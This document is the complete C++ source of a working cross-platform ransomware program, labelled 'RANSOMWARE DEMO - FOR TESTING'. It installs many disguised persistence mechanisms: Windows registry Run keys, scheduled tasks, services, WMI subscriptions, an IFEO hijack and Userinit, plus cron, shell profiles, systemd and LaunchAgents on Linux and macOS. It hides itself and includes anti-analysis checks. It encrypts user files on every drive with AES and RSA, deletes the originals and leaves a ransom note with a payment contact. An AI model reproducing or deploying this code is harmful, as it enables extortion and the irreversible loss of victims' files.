#include <cryptlib.h>
#include <aes.h>
#include <rsa.h>
#include <osrng.h>
#include <modes.h>
#include <filters.h>
#include <files.h>

#ifdef _WIN32
#include <windows.h>
#include <shlobj.h>
#include <tlhelp32.h>
#else
#include <unistd.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <pwd.h>
#include <grp.h>
#include <dirent.h>
#include <fcntl.h>
#endif

#include <iostream>
#include <fstream>
#include <vector>
#include <string>
#include <algorithm>
#include <cctype>
#include <filesystem>
#include <cstdlib>
#include <thread>
#include <chrono>
#include <random>
#include <cstring>
#include <ctime>

using namespace CryptoPP;
namespace fs = std::filesystem;

// ====================== KONFIGURASI ======================
const std::vector<std::string> TARGET_EXTENSIONS = {
    ".txt", ".doc", ".docx", ".pdf", ".xls", ".xlsx", ".ppt", ".pptx",
    ".jpg", ".jpeg", ".png", ".gif", ".mp4", ".mov", ".avi",
    ".sql", ".db", ".cpp", ".h", ".py", ".js", ".ts",
    ".csv", ".zip", ".rar", ".7z", ".md"
};

const std::vector<std::string> ENCRYPTED_EXTENSIONS = {
    ".lazy"
};

const std::vector<std::string> EXCLUDE_KEYWORDS = {
    "winlogon.exe", ".dll", ".sys", ".exe", ".ini", "pagefile.sys", "hiberfil.sys",
    "rs", "rs.cpp", "rs_debug", "generate_keys"
};

const std::string LOG_FILE = "affected_files.log";

const std::vector<std::string> CRITICAL_SKIP_PREFIXES = {
#ifdef _WIN32
    "C:\\Windows\\", "C:\\Program Files\\", "C:\\Program Files (x86)\\",
    "C:\\$Recycle.Bin\\", "C:\\System Volume Information\\",
    "C:\\PerfLogs\\", "C:\\Recovery\\"
#else
    "/bin/", "/sbin/", "/etc/", "/dev/", "/proc/", "/sys/", "/lib/", "/lib64/",
    "/usr/", "/var/log/", "/run/", "/boot/", "/root/.ssh/", "/etc/ssh/",
    "/snap/", "/var/lib/snapd/"
#endif
};

const std::string PUBLIC_KEY_FILE = "rsa_public.der";

// ====================== PERSISTENCE CLASS ======================

class PersistenceManager {
private:
    std::string current_exe;
    std::string persistent_path;
    bool is_admin;
    
#ifdef _WIN32
    // Windows-specific persistence methods
    void install_registry_run() {
        HKEY hKey;
        std::vector<std::pair<HKEY, std::string>> registry_locations = {
            {HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run"},
            {HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce"},
            {HKEY_LOCAL_MACHINE, "Software\\Microsoft\\Windows\\CurrentVersion\\Run"}
        };
        
        std::vector<std::string> hidden_names = {
            "WindowsUpdate", "MicrosoftEdgeUpdate", "AdobeFlashUpdate",
            "JavaUpdate", "ChromeUpdate", "DriverUpdate", "SecurityHealth"
        };
        
        srand(time(NULL));
        
        for (const auto& loc : registry_locations) {
            if (RegOpenKeyExA(loc.first, loc.second.c_str(), 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
                std::string name = hidden_names[rand() % hidden_names.size()];
                RegSetValueExA(hKey, name.c_str(), 0, REG_SZ, 
                              (BYTE*)persistent_path.c_str(), persistent_path.size() + 1);
                RegCloseKey(hKey);
                std::cout << "[✓] Registry persistence added: " << name << "\n";
            }
        }
    }
    
    void install_scheduled_task() {
        std::string task_name = "MicrosoftEdgeUpdateTask";
        std::string cmd = "schtasks /create /tn \"" + task_name + "\" /tr \"" + 
                          persistent_path + "\" /sc daily /st 09:00 /f";
        system(cmd.c_str());
        std::cout << "[✓] Scheduled task created\n";
        
        // Also create at logon
        cmd = "schtasks /create /tn \"" + task_name + "Logon\" /tr \"" + 
              persistent_path + "\" /sc onlogon /f";
        system(cmd.c_str());
    }
    
    void install_startup_folder() {
        char path[MAX_PATH];
        
        // Current User Startup
        SHGetFolderPathA(NULL, CSIDL_STARTUP, NULL, 0, path);
        std::string startup = std::string(path) + "\\SystemHelper.exe";
        
        std::ifstream src(current_exe, std::ios::binary);
        std::ofstream dst(startup, std::ios::binary);
        dst << src.rdbuf();
        dst.close();
        
        // Hide file
        SetFileAttributesA(startup.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
        std::cout << "[✓] Startup folder persistence added\n";
    }
    
    void install_service() {
        if (!is_admin) return;
        
        SC_HANDLE scm = OpenSCManager(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
        if (scm) {
            SC_HANDLE service = CreateServiceA(
                scm,
                "WindowsUpdateService",
                "Windows Update Service",
                SERVICE_ALL_ACCESS,
                SERVICE_WIN32_OWN_PROCESS,
                SERVICE_AUTO_START,
                SERVICE_ERROR_IGNORE,
                persistent_path.c_str(),
                NULL, NULL, NULL, NULL, NULL
            );
            
            if (service) {
                StartService(service, 0, NULL);
                CloseHandle(service);
                std::cout << "[✓] Windows service installed\n";
            }
            CloseServiceHandle(scm);
        }
    }
    
    void install_wmi_persistence() {
        if (!is_admin) return;
        
        std::string wmi_script = 
            "powershell -Command \"$filter = ([wmiclass]\\\"\\\\\\\\.\\\\root\\\\subscription:__EventFilter\\\").CreateInstance(); "
            "$filter.QueryLanguage = \\\"WQL\\\"; "
            "$filter.Query = \\\"SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'\\\"; "
            "$filter.Name = \\\"SystemMonitor\\\"; "
            "$filter.EventNamespace = \\\"root\\\\cimv2\\\"; "
            "$filter.Put(); "
            "$consumer = ([wmiclass]\\\"\\\\\\\\.\\\\root\\\\subscription:CommandLineEventConsumer\\\").CreateInstance(); "
            "$consumer.Name = \\\"SystemMonitorConsumer\\\"; "
            "$consumer.CommandLineTemplate = \\\"" + persistent_path + "\\\"; "
            "$consumer.Put(); "
            "$binding = ([wmiclass]\\\"\\\\\\\\.\\\\root\\\\subscription:__FilterToConsumerBinding\\\").CreateInstance(); "
            "$binding.Filter = $filter; "
            "$binding.Consumer = $consumer; "
            "$binding.Put();\"";
        
        system(wmi_script.c_str());
        std::cout << "[✓] WMI persistence installed\n";
    }
    
    void install_image_file_execution_options() {
        if (!is_admin) return;
        
        HKEY hKey;
        std::string target = "notepad.exe";
        std::string key_path = "Software\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\" + target;
        
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, key_path.c_str(), 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
            RegSetValueExA(hKey, "Debugger", 0, REG_SZ, 
                          (BYTE*)persistent_path.c_str(), persistent_path.size() + 1);
            RegCloseKey(hKey);
            std::cout << "[✓] IFEO persistence installed\n";
        }
    }
    
    void install_userinit() {
        if (!is_admin) return;
        
        HKEY hKey;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, 
            "Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
            
            char userinit[1024];
            DWORD size = sizeof(userinit);
            RegQueryValueExA(hKey, "Userinit", NULL, NULL, (BYTE*)userinit, &size);
            
            std::string new_userinit = std::string(userinit) + "," + persistent_path;
            RegSetValueExA(hKey, "Userinit", 0, REG_SZ, 
                          (BYTE*)new_userinit.c_str(), new_userinit.size() + 1);
            RegCloseKey(hKey);
            std::cout << "[✓] Userinit persistence installed\n";
        }
    }
    
#else
    // Linux/macOS persistence methods
    void install_cron_persistence() {
        std::string cron_cmd = persistent_path + " > /dev/null 2>&1";
        
        // User crontab
        std::string user_cron = "*/30 * * * * " + cron_cmd;
        std::string cmd = "(crontab -l 2>/dev/null; echo \"" + user_cron + "\") | crontab -";
        int result = system(cmd.c_str());
        if (result == 0) {
            std::cout << "[✓] Cron job installed\n";
        }
        
        // System crontab (if root)
        if (is_admin) {
            std::ofstream cron("/etc/cron.d/system-update");
            cron << "*/15 * * * * root " + persistent_path + "\n";
            cron.close();
            std::cout << "[✓] System cron installed\n";
        }
    }
    
    void install_profile_persistence() {
        std::string persistent_path = this->persistent_path;
        
        // Get home directory
        const char* home = getenv("HOME");
        if (!home) {
            struct passwd* pw = getpwuid(getuid());
            if (pw) home = pw->pw_dir;
        }
        
        if (home) {
            std::string home_str(home);
            
            // User profiles
            std::vector<std::string> profile_files = {
                home_str + "/.bashrc",
                home_str + "/.bash_profile",
                home_str + "/.zshrc",
                home_str + "/.profile"
            };
            
            for (const auto& file : profile_files) {
                std::string cmd = "echo '" + persistent_path + " &' >> " + file;
                system(cmd.c_str());
            }
            std::cout << "[✓] Profile persistence installed\n";
        }
        
        // System profile
        if (is_admin) {
            std::ofstream profile("/etc/profile.d/update.sh");
            profile << persistent_path + " &\n";
            profile.close();
            chmod("/etc/profile.d/update.sh", 0755);
            std::cout << "[✓] System profile installed\n";
        }
    }
    
    void install_systemd_service() {
        #ifdef __linux__
        if (!is_admin) return;
        
        std::string service = 
            "[Unit]\n"
            "Description=System Update Service\n"
            "After=network.target\n\n"
            "[Service]\n"
            "Type=simple\n"
            "ExecStart=" + persistent_path + "\n"
            "Restart=always\n"
            "RestartSec=60\n\n"
            "[Install]\n"
            "WantedBy=multi-user.target\n";
        
        std::ofstream service_file("/etc/systemd/system/system-update.service");
        service_file << service;
        service_file.close();
        
        system("systemctl daemon-reload");
        system("systemctl enable system-update.service");
        system("systemctl start system-update.service");
        std::cout << "[✓] Systemd service installed\n";
        #endif
    }
    
    #ifdef __APPLE__
    void install_launch_agent() {
        const char* home = getenv("HOME");
        if (!home) return;
        
        std::string agent_plist = 
            "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
            "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
            "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
            "<plist version=\"1.0\">\n"
            "<dict>\n"
            "    <key>Label</key>\n"
            "    <string>com.apple.update</string>\n"
            "    <key>ProgramArguments</key>\n"
            "    <array>\n"
            "        <string>" + persistent_path + "</string>\n"
            "    </array>\n"
            "    <key>RunAtLoad</key>\n"
            "    <true/>\n"
            "</dict>\n"
            "</plist>\n";
        
        // User LaunchAgents
        std::string user_agent = std::string(home) + "/Library/LaunchAgents/com.apple.update.plist";
        std::ofstream ua(user_agent);
        ua << agent_plist;
        ua.close();
        
        system(("launchctl load " + user_agent).c_str());
        std::cout << "[✓] LaunchAgent installed\n";
    }
    #endif
#endif
    
    void hide_file() {
#ifdef _WIN32
        SetFileAttributesA(persistent_path.c_str(), 
                          FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
        std::cout << "[✓] File hidden\n";
#else
        std::string dir = persistent_path.substr(0, persistent_path.find_last_of('/'));
        std::string file = persistent_path.substr(persistent_path.find_last_of('/') + 1);
        
        // Only hide if not already hidden
        if (file[0] != '.') {
            std::string hidden_path = dir + "/." + file;
            rename(persistent_path.c_str(), hidden_path.c_str());
            persistent_path = hidden_path;
            std::cout << "[✓] File hidden as: " << persistent_path << "\n";
        }
#endif
    }
    
    bool copy_to_persistent() {
        std::cout << "[*] Copying to: " << persistent_path << "\n";
        
        std::ifstream src(current_exe, std::ios::binary);
        std::ofstream dst(persistent_path, std::ios::binary);
        
        if (!src || !dst) {
            std::cout << "[!] Failed to open files\n";
            return false;
        }
        
        dst << src.rdbuf();
        dst.close();
        src.close();
        
#ifdef _WIN32
        // Set as system file
        SetFileAttributesA(persistent_path.c_str(), FILE_ATTRIBUTE_SYSTEM);
#else
        // Set executable permission
        chmod(persistent_path.c_str(), 0755);
#endif
        
        std::cout << "[✓] File copied successfully\n";
        return true;
    }
    
    std::string get_persistent_location() {
#ifdef _WIN32
        char path[MAX_PATH];
        
        if (is_admin) {
            GetWindowsDirectoryA(path, MAX_PATH);
            return std::string(path) + "\\System32\\drivers\\svchost.exe";
        } else {
            GetTempPathA(MAX_PATH, path);
            return std::string(path) + "\\MicrosoftEdgeUpdate.exe";
        }
#else
        if (is_admin) {
            return "/usr/bin/.systemd-update";
        } else {
            const char* home = getenv("HOME");
            if (!home) {
                struct passwd* pw = getpwuid(getuid());
                if (pw) home = pw->pw_dir;
            }
            if (home) {
                return std::string(home) + "/.config/.pulseaudio";
            }
            return "/tmp/.update";
        }
#endif
    }
    
    bool check_admin() {
#ifdef _WIN32
        BOOL isAdmin = FALSE;
        SID_IDENTIFIER_AUTHORITY NtAuthority = SECURITY_NT_AUTHORITY;
        PSID AdministratorsGroup;
        if (AllocateAndInitializeSid(&NtAuthority, 2,
            SECURITY_BUILTIN_DOMAIN_RID, DOMAIN_ALIAS_RID_ADMINS,
            0, 0, 0, 0, 0, 0, &AdministratorsGroup)) {
            CheckTokenMembership(NULL, AdministratorsGroup, &isAdmin);
            FreeSid(AdministratorsGroup);
        }
        return isAdmin;
#else
        return geteuid() == 0;
#endif
    }
    
    std::string get_current_exe() {
#ifdef _WIN32
        char path[MAX_PATH];
        GetModuleFileNameA(NULL, path, MAX_PATH);
        return std::string(path);
#else
        char path[1024];
        ssize_t len = readlink("/proc/self/exe", path, sizeof(path)-1);
        if (len != -1) {
            path[len] = '\0';
            return std::string(path);
        }
        return "";
#endif
    }
    
public:
    PersistenceManager() {
        current_exe = get_current_exe();
        is_admin = check_admin();
        persistent_path = get_persistent_location();
        
        std::cout << "[DEBUG] Current exe: " << current_exe << "\n";
        std::cout << "[DEBUG] Is admin: " << (is_admin ? "yes" : "no") << "\n";
    }
    
    void install_all() {
        std::cout << "\n[*] Installing persistence mechanisms...\n";
        
        // Don't install if already in persistent location
        if (current_exe == persistent_path) {
            std::cout << "[*] Already running from persistent location\n";
            return;
        }
        
        // Copy to persistent location
        if (!copy_to_persistent()) {
            std::cout << "[!] Failed to copy to persistent location\n";
            return;
        }
        
        // Hide the file
        hide_file();
        
#ifdef _WIN32
        // Windows persistence methods
        install_registry_run();
        install_scheduled_task();
        install_startup_folder();
        
        if (is_admin) {
            install_service();
            install_wmi_persistence();
            install_image_file_execution_options();
            install_userinit();
        }
        
        std::cout << "[✓] Windows persistence installed\n";
        
#elif defined(__linux__)
        // Linux persistence methods
        install_cron_persistence();
        install_profile_persistence();
        
        if (is_admin) {
            install_systemd_service();
        }
        
        std::cout << "[✓] Linux persistence installed\n";
        
#elif defined(__APPLE__)
        // macOS persistence methods
        install_cron_persistence();
        install_profile_persistence();
        install_launch_agent();
        
        std::cout << "[✓] macOS persistence installed\n";
#endif
        
        std::cout << "[*] Location: " << persistent_path << "\n\n";
    }
    
    void check_and_reinstall() {
        while (true) {
            std::this_thread::sleep_for(std::chrono::hours(1));
            
            if (!fs::exists(persistent_path)) {
                std::cout << "[*] Persistence removed, reinstalling...\n";
                install_all();
            } else {
                std::cout << "[*] Persistence check: OK\n";
            }
        }
    }
    
    bool is_persistent() {
        return current_exe == persistent_path;
    }
};

// ====================== HELPER FUNCTIONS ======================

bool is_virtual_machine() {
#ifdef _WIN32
    SYSTEM_INFO si; GetSystemInfo(&si);
    if (si.dwNumberOfProcessors <= 2) return true;

    MEMORYSTATUSEX mem; mem.dwLength = sizeof(mem);
    GlobalMemoryStatusEx(&mem);
    if (mem.ullTotalPhys < (2ULL * 1024 * 1024 * 1024)) return true;
    
    // Check for VM processes
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);
    
    if (Process32First(hSnapshot, &pe)) {
        do {
            std::string proc = pe.szExeFile;
            std::transform(proc.begin(), proc.end(), proc.begin(), ::tolower);
            if (proc.find("vbox") != std::string::npos ||
                proc.find("vmware") != std::string::npos ||
                proc.find("xensource") != std::string::npos) {
                CloseHandle(hSnapshot);
                return true;
            }
        } while (Process32Next(hSnapshot, &pe));
    }
    CloseHandle(hSnapshot);
#endif
    return false;
}

bool is_debugger_present() {
#ifdef _WIN32
    return IsDebuggerPresent() != 0;
#else
    std::ifstream status("/proc/self/status");
    std::string line;
    while (getline(status, line)) {
        if (line.find("TracerPid:") == 0) {
            int pid = std::stoi(line.substr(10));
            return pid != 0;
        }
    }
    return false;
#endif
}

std::string to_lower(const std::string& s) {
    std::string lower = s;
    std::transform(lower.begin(), lower.end(), lower.begin(),
                   [](unsigned char c){ return std::tolower(c); });
    return lower;
}

bool ends_with(const std::string& str, const std::string& suffix) {
    if (suffix.size() > str.size()) return false;
    return str.compare(str.size() - suffix.size(), suffix.size(), suffix) == 0;
}

bool should_encrypt(const std::string& filepath) {
    std::string filename = fs::path(filepath).filename().string();
    std::string lname = to_lower(filename);

    // Skip if already encrypted
    for (const auto& ext : ENCRYPTED_EXTENSIONS)
        if (ends_with(lname, ext)) return false;

    // Skip excluded keywords
    for (const auto& kw : EXCLUDE_KEYWORDS)
        if (lname.find(to_lower(kw)) != std::string::npos) return false;

    // Check target extensions
    for (const auto& ext : TARGET_EXTENSIONS)
        if (ends_with(lname, ext)) return true;

    return false;
}

bool is_critical_path(const std::string& path) {
    std::string lpath = to_lower(path);
    for (const auto& prefix : CRITICAL_SKIP_PREFIXES)
        if (lpath.find(to_lower(prefix)) == 0) return true;
    return false;
}

// ====================== RSA PUBLIC KEY LOADER ======================

RSA::PublicKey load_public_key(const std::string& filename) {
    RSA::PublicKey pub;
    FileSource file(filename.c_str(), true);
    pub.Load(file);
    return pub;
}

// ====================== ENCRYPT AES KEY DENGAN PUBLIC KEY ======================

void rsa_encrypt_aes_key(const SecByteBlock& aes_key, std::string& out_encrypted) {
    AutoSeededRandomPool rng;
    RSA::PublicKey pub = load_public_key(PUBLIC_KEY_FILE);

    RSAES_OAEP_SHA_Encryptor enc(pub);
    StringSource(aes_key, aes_key.size(), true,
        new PK_EncryptorFilter(rng, enc, new StringSink(out_encrypted))
    );
}

// ====================== ENCRYPT FILE ======================

void encrypt_file(const std::string& filepath, const SecByteBlock& key, const byte* iv) {
    try {
        std::cout << "  [*] Encrypting: " << filepath << "\n";
        
        std::string plaintext;
        FileSource(filepath.c_str(), true, new StringSink(plaintext));

        CBC_Mode<AES>::Encryption enc;
        enc.SetKeyWithIV(key, key.size(), iv);

        std::string ciphertext;
        StringSource(plaintext, true,
            new StreamTransformationFilter(enc, new StringSink(ciphertext))
        );

        std::string encpath = filepath + ".lazy";
        FileSink out(encpath.c_str());
        out.Put(iv, AES::BLOCKSIZE);
        out.Put(reinterpret_cast<const byte*>(ciphertext.data()), ciphertext.size());

        std::error_code ec;
        fs::remove(filepath, ec);

        std::ofstream log(LOG_FILE, std::ios::app);
        if (log) log << filepath << " → " << encpath << "\n";
        
        std::cout << "  [✓] Encrypted: " << filepath << "\n";
    }
    catch (const std::exception& e) {
        std::cout << "  [✗] Failed: " << e.what() << "\n";
    }
}

// ====================== ENCRYPT DIRECTORY ======================

void encrypt_directory(const std::string& root, const SecByteBlock& key, const byte* iv) {
    std::cout << "[*] Scanning directory: " << root << "\n";
    int count = 0;
    
    try {
        for (const auto& entry : fs::recursive_directory_iterator(
                root, fs::directory_options::skip_permission_denied)) {

            if (!entry.is_regular_file()) continue;

            std::string path = entry.path().string();
            
            // Skip critical system paths
            if (is_critical_path(path)) continue;
            
            // Check if file should be encrypted
            if (should_encrypt(path)) {
                encrypt_file(path, key, iv);
                count++;
            }
        }
        std::cout << "[✓] Encrypted " << count << " files in " << root << "\n\n";
    }
    catch (const std::exception& e) {
        std::cout << "[!] Error scanning " << root << ": " << e.what() << "\n";
    }
}

// ====================== TARGET ROOTS ======================

std::vector<std::string> get_all_roots() {
    std::vector<std::string> roots;
    
    // Untuk testing, gunakan current directory dulu
   
    
    // Nanti bisa di-uncomment untuk full system
    
#ifdef _WIN32
    for (char d = 'C'; d <= 'Z'; ++d) {
        std::string drive = std::string(1, d) + ":\\";
        std::error_code ec;
        if (fs::exists(drive, ec) && !ec) roots.push_back(drive);
    }
#else
    roots.push_back("/");
#endif
    
    
    return roots;
}

// ====================== ANTI-ANALYSIS ======================

bool should_run() {
    std::cout << "[*] Anti-analysis checks disabled for testing\n";
    return true;
    
    /*
    // Original code - commented out for testing
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> dis(5000, 15000);
    std::this_thread::sleep_for(std::chrono::milliseconds(dis(gen)));
    
    if (is_debugger_present()) {
        std::cout << "[!] Debugger detected, exiting\n";
        return false;
    }
    
    if (is_virtual_machine()) {
        std::cout << "[!] VM detected, exiting\n";
        return false;
    }
    
    return true;
    */
}

// ====================== MAIN ======================

int main() {
    std::cout << "\n========================================\n";
    std::cout << "     RANSOMWARE DEMO - FOR TESTING     \n";
    std::cout << "========================================\n\n";
    
    std::cout << "[DEBUG] Program started\n";
    std::cout << "[DEBUG] Current path: " << fs::current_path() << "\n";
    
    // List files in current directory
    std::cout << "\n[DEBUG] Files in current directory:\n";
    try {
        for (const auto& entry : fs::directory_iterator(".")) {
            std::cout << "    " << entry.path().string() << "\n";
        }
    } catch (const std::exception& e) {
        std::cout << "    Error listing directory: " << e.what() << "\n";
    }
    std::cout << "\n";

    // Hide console window on Windows
#ifdef _WIN32
    HWND hWnd = GetConsoleWindow();
    ShowWindow(hWnd, SW_HIDE);
#endif

    // Anti-analysis checks
    if (!should_run()) {
        std::this_thread::sleep_for(std::chrono::seconds(5));
        return 0;
    }

    // Initialize persistence
    std::cout << "[*] Initializing persistence manager...\n";
    PersistenceManager persistence;
    
    // Install persistence if not already persistent
    if (!persistence.is_persistent()) {
        persistence.install_all();
        
        // Start persistence monitoring thread
        std::cout << "[*] Starting persistence monitor thread...\n";
        std::thread persistence_thread(&PersistenceManager::check_and_reinstall, &persistence);
        persistence_thread.detach();
    } else {
        std::cout << "[*] Already running from persistent location\n";
    }

    // Check for public key
    std::cout << "[*] Checking for public key: " << PUBLIC_KEY_FILE << "\n";
    if (!fs::exists(PUBLIC_KEY_FILE)) {
        std::cout << "[!] Public key not found!\n";
        std::cout << "[!] Please run generate_keys first\n";
        return 1;
    }
    std::cout << "[✓] Public key found\n";

    // Generate encryption keys
    std::cout << "[*] Generating AES-256 key and IV...\n";
    AutoSeededRandomPool prng;
    SecByteBlock key(32);
    byte iv[AES::BLOCKSIZE];
    
    prng.GenerateBlock(key, key.size());
    prng.GenerateBlock(iv, sizeof(iv));
    std::cout << "[✓] AES key generated (" << key.size() << " bytes)\n";

    // Encrypt AES key with RSA
    std::cout << "[*] Encrypting AES key with RSA public key...\n";
    std::string enc_key;
    rsa_encrypt_aes_key(key, enc_key);
    std::cout << "[✓] AES key encrypted\n";

    // Save encrypted key
    std::cout << "[*] Saving encrypted key to: aes_key.enc\n";
    FileSink keyfile("aes_key.enc");
    keyfile.Put(reinterpret_cast<const byte*>(enc_key.data()), enc_key.size());
    std::cout << "[✓] Encrypted key saved\n";

    // Start encryption
    std::cout << "\n[*] Starting encryption process...\n\n";
    auto roots = get_all_roots();
    for (const auto& root : roots) {
        encrypt_directory(root, key, iv);
    }

    // Create ransom note
    std::cout << "[*] Creating ransom note...\n";
    std::ofstream note("README_LOCKED.txt");
    note << "YOUR FILES HAVE BEEN ENCRYPTED!\n";
    note << "================================\n\n";
    note << "All your important files have been encrypted with AES-256.\n";
    note << "To recover your files, you need to purchase a decryption key.\n\n";
    note << "Contact: decryption@onionmail.org\n";
    #ifdef _WIN32
    note << "Your Unique ID: " << std::hex << GetCurrentProcessId() << "\n";
    #else
    note << "Your Unique ID: " << std::hex << getpid() << "\n";
    #endif
    note.close();
    std::cout << "[✓] Ransom note created: README_LOCKED.txt\n";

    // Clean up sensitive data
    memset(key.data(), 0, key.size());
    memset(iv, 0, sizeof(iv));
    std::cout << "\n[✓] Program completed successfully\n";
    std::cout << "========================================\n\n";

    return 0;
}
